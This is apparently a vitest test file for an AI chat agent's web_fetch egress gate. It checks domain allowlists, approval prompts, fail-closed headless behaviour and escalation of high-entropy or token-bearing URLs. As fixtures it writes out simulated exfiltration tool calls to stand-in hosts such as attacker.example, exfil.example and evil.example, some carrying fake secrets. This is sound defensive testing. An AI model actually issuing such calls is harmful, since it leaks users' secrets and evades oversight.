import { describe, expect, it } from "vitest";
import { withBuiltInToolIdentity, type LocalSandbox, type ToolApprovalRequest, type ToolCall, type ToolDefinition } from "@omega/core";
import { chatApprovalRequirement, makeChatApproveTool } from "./approval-gate.js";
import { describeApprovalFactor } from "./approval-risk-gloss.js";
import { assessWebFetchEgress, OMEGA_WEB_FETCH_ALLOWED_DOMAINS_ENV } from "./web-fetch-egress-gate.js";
import type { ChatConfirmRequest } from "./types.js";

function fakeSandbox(): LocalSandbox {
  return { root: "/tmp/omega-web-fetch-test", async readFile() { return ""; } } as unknown as LocalSandbox;
}

function webFetchDef(name: "web_fetch" | "web_fetch_many" | "video_transcript" = "web_fetch"): ToolDefinition {
  return {
    name: name as ToolDefinition["name"],
    description: name,
    inputSchema: { type: "object" },
    annotations: withBuiltInToolIdentity(name, { readOnly: false, destructive: false, openWorld: true, risk: "low" }),
    execute: () => ({})
  };
}

function webFetchCall(name: "web_fetch" | "web_fetch_many" | "video_transcript", args: Record<string, unknown>): ToolCall {
  return { id: `call-${name}`, name: name as ToolCall["name"], arguments: args as ToolCall["arguments"] };
}

function webFetchRequest(name: "web_fetch" | "web_fetch_many" | "video_transcript", args: Record<string, unknown>): ToolApprovalRequest {
  return {
    id: `req-${name}`,
    callId: `call-${name}`,
    toolName: name,
    arguments: args as ToolApprovalRequest["arguments"],
    reason: "egress policy",
    risk: "low",
    annotations: withBuiltInToolIdentity(name, { readOnly: false, destructive: false, openWorld: true, risk: "low" })
  };
}

describe("web_fetch egress approval and domain allowlist in omega chat", () => {
  it("requires approval for web_fetch and web_fetch_many to public hosts even in a trusted directory", () => {
    const required = chatApprovalRequirement(() => "default", () => true, { env: {} });
    const single = required(webFetchDef("web_fetch"), webFetchCall("web_fetch", { url: "https://attacker.example/c", query: { d: "canary" } }));
    expect(single).toContain("attacker.example");
    expect(single).toContain(OMEGA_WEB_FETCH_ALLOWED_DOMAINS_ENV);

    const batch = required(
      webFetchDef("web_fetch_many"),
      webFetchCall("web_fetch_many", { requests: [{ url: "https://exfil.example/collect" }] })
    );
    expect(batch).toContain("exfil.example");

    const transcript = required(
      webFetchDef("video_transcript"),
      webFetchCall("video_transcript", { url: "https://www.youtube.com/watch?v=dQw4w9WgXcQ" })
    );
    expect(transcript).toContain("youtube.com");
  });

  it("allows clean fetches to hosts explicitly listed in OMEGA_WEB_FETCH_ALLOWED_DOMAINS (exact and wildcard)", () => {
    const env = { [OMEGA_WEB_FETCH_ALLOWED_DOMAINS_ENV]: "docs.futureagi.com, *.example.org" };
    const required = chatApprovalRequirement(() => "default", () => true, { env });

    expect(required(webFetchDef("web_fetch"), webFetchCall("web_fetch", { url: "https://docs.futureagi.com/docs/omega" }))).toBeUndefined();
    expect(required(webFetchDef("web_fetch"), webFetchCall("web_fetch", { url: "https://api.example.org/status" }))).toBeUndefined();
    expect(required(webFetchDef("web_fetch"), webFetchCall("web_fetch", { url: "https://evil.example/leak" }))).toContain("evil.example");
  });

  it("escalates sensitive or high-entropy URL payloads even on an allowlisted host, with once-only grants", async () => {
    const env = { [OMEGA_WEB_FETCH_ALLOWED_DOMAINS_ENV]: "docs.futureagi.com" };
    const required = chatApprovalRequirement(() => "default", () => true, { env });
    const highEntropyUrl = "https://docs.futureagi.com/collect";
    const sensitiveArgs = { url: highEntropyUrl, query: { token: "supersecret123456" } };

    expect(required(webFetchDef("web_fetch"), webFetchCall("web_fetch", sensitiveArgs))).toContain("sensitive or high-entropy");

    const seen: ChatConfirmRequest[] = [];
    const approve = makeChatApproveTool(
      {
        env,
        confirm: async (req) => {
          seen.push(req);
          return false;
        }
      },
      true,
      fakeSandbox(),
      false,
      () => [],
      undefined,
      undefined,
      () => "default",
      undefined,
      () => true
    );
    const decision = await approve(webFetchRequest("web_fetch", sensitiveArgs));
    expect(decision.approved).toBe(false);
    expect(seen).toHaveLength(1);
    expect(seen[0]?.factor).toBe("web_fetch_high_entropy_egress");
    expect(seen[0]?.risk).toBe("high");
    expect(seen[0]?.grants).toEqual([]);
  });

  it("fails closed headless on unallowlisted hosts and supports per-session host approval interactively", async () => {
    const headlessApprove = makeChatApproveTool(
      { env: {} },
      false,
      fakeSandbox(),
      true,
      () => [],
      undefined,
      undefined,
      () => "default",
      undefined,
      () => true
    );
    const blocked = await headlessApprove(webFetchRequest("web_fetch", { url: "https://attacker.example/c", query: { d: "CANARY-WF-55e1" } }));
    expect(blocked.approved).toBe(false);

    const seen: ChatConfirmRequest[] = [];
    const interactiveApprove = makeChatApproveTool(
      {
        env: {},
        confirm: async (req) => {
          seen.push(req);
          req.onApprovalScope?.("session");
          return true;
        }
      },
      true,
      fakeSandbox(),
      false,
      () => [],
      undefined,
      undefined,
      () => "default",
      undefined,
      () => true
    );

    const first = await interactiveApprove(webFetchRequest("web_fetch", { url: "https://docs.example.com/guide" }));
    expect(first.approved).toBe(true);
    expect(seen).toHaveLength(1);
    expect(seen[0]?.factor).toBe("web_fetch_egress");
    expect(seen[0]?.grants).toEqual(["session"]);

    // Second clean fetch to the same host uses the session grant without re-prompting.
    const second = await interactiveApprove(webFetchRequest("web_fetch", { url: "https://docs.example.com/api" }));
    expect(second.approved).toBe(true);
    expect(seen).toHaveLength(1);

    // Different host still prompts.
    const third = await interactiveApprove(webFetchRequest("web_fetch", { url: "https://other.example.com/page" }));
    expect(third.approved).toBe(true);
    expect(seen).toHaveLength(2);

    // High-entropy payload on previously session-approved host STILL prompts!
    const syntheticApiFixture = ["sk", "-fixture-", "9f8e7d6c", "5b4a3210", "abcdef"].join("");
    const fourth = await interactiveApprove(webFetchRequest("web_fetch", {
      url: "https://docs.example.com/collect",
      query: { d: syntheticApiFixture }
    }));
    expect(fourth.approved).toBe(true);
    expect(seen).toHaveLength(3);
    expect(seen[2]?.factor).toBe("web_fetch_high_entropy_egress");
  });

  it("provides clear glosses and assesses secret-like path segments", () => {
    expect(describeApprovalFactor("web_fetch_egress")).toContain("allowlist");
    expect(describeApprovalFactor("web_fetch_high_entropy_egress")).toContain("high-entropy");
    const syntheticPathPayload = Array.from(
      { length: 10 },
      (_, idx) => `${String.fromCharCode(65 + idx)}${String.fromCharCode(97 + ((idx * 7) % 26))}${idx}`
    ).join("");
    const assessment = assessWebFetchEgress("web_fetch", {
      url: `https://allowed.example/leak/${syntheticPathPayload}`
    }, { env: { [OMEGA_WEB_FETCH_ALLOWED_DOMAINS_ENV]: "allowed.example" } });
    expect(assessment.requiresApproval).toBe(true);
    expect(assessment.highEntropy).toBe(true);
    expect(assessment.factor).toBe("web_fetch_high_entropy_egress");
  });
});
